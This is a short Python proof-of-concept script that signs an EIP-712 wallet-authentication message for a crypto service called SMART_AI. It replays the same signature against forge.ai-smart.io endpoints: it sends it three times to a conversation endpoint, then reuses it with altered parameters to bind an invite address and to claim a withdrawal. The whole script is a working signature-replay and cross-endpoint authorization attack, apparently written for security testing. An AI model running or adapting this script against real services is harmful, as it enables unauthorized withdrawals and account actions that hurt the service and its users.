import time, random, json, requests
from eth_account import Account
from eth_account.messages import encode_typed_data

acct = Account.from_key(PRIVATE_KEY)  # 自建测试地址
DOMAIN = {"name": "SMART_AI", "version": "2.2", "chainId": 202002,
          "verifyingContract": "0x0000000000000000000000000000000000000000"}
TYPES = {"AuthMessage": [
    {"name": "address", "type": "address"},
    {"name": "expire",  "type": "string"},
    {"name": "nonce",   "type": "string"},
    {"name": "message", "type": "string"}]}
TEXT = "welcome to smart ai! Please sign this message to verify your wallet ownership."

def make_sig(expire_delta=300, nonce=None):
    m = {"address": acct.address, "expire": str(int(time.time()) + expire_delta),
         "nonce": nonce or str(random.randint(0, 999999)), "message": TEXT}
    h = acct.sign_message(encode_typed_data(domain_data=DOMAIN,
                                            message_types=TYPES, message_data=m)).signature.hex()
    s = h[2:] if h.startswith("0x") else h   # 关键坑：eth_account 0.14 的 HexBytes.hex() 无 0x
    return {"address": acct.address, "expire": m["expire"], "nonce": m["nonce"],
            "r": s[:64], "s": s[64:128], "v": s[128:130]}

BASE = "https://forge.ai-smart.io/collection/mar"
sig = make_sig()
for i in range(3):  # 同一签名重放
    r = requests.post(f"{BASE}/messages/establishConversation", json=sig, timeout=15)
    print(i, r.status_code, r.text[:200])
# 跨接口：只改业务参数，不改 r/s/v
print(requests.get(f"{BASE}/invite/record/binding",
      params={**sig, "address": "0x00000000000000000000000000000000deadbeef",
              "bindAddress": acct.address}).text)
print(requests.get(f"{BASE}/withdraw/record/claim",
      params={**sig, "address": acct.address, "amount": "1"}).text)